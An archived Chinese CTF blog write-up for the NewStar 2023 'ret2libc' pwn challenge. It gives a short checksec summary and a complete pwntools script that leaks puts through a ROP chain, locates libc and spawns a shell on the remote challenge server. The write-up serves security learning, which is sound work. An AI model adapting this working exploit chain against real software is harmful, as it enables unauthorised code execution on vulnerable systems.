---
title: newstar2023 week2 - ret2libc
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/02/W2_ret2libc
published_at: '2023-10-02'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:cd6bf4b911977c8decb4a2559b7f8fa062f27aa9f6145ce81eb83bd598e05bc8
---

> **原文标题**：newstar2023 week2 - ret2libc
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/02/W2_ret2libc>
> **发布日期**：2023-10-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`ret2libc`, NX on, PIE off, Canary off, RELRO partial
ghidra分析为64位程序

## 解题思路

参考我的moectf2023和cbctf的wp，很常规的一题

## EXPLOIT

```iseeu
import LibcSearcher
from pwn import *
sh = remote('node4.buuoj.cn', 29167)
elf = ELF('ret2libc')

putsPlt = elf.plt['puts']
putsGot = elf.got['puts']
popRdiAddr = 0x400763
mainAddr = elf.symbols['main']

# payload 1
sh.sendline(b'0'*0x28 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(mainAddr))

sh.recvuntil(b'time\n') # skip
data = sh.recv()
putsGotAddr = u64(data[:6] + b'\0\0')
libc = LibcSearcher.LibcSearcher('puts', putsGotAddr & 0xfff)
libcBase = putsGotAddr - libc.dump('puts')
shstrAddr = libcBase + libc.dump('str_bin_sh')
systemAddr = libcBase + libc.dump('system')
retAddr = 0x4006f1

# payload 2
sh.sendline(b'0'*0x28 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

sh.interactive()
```

Done.
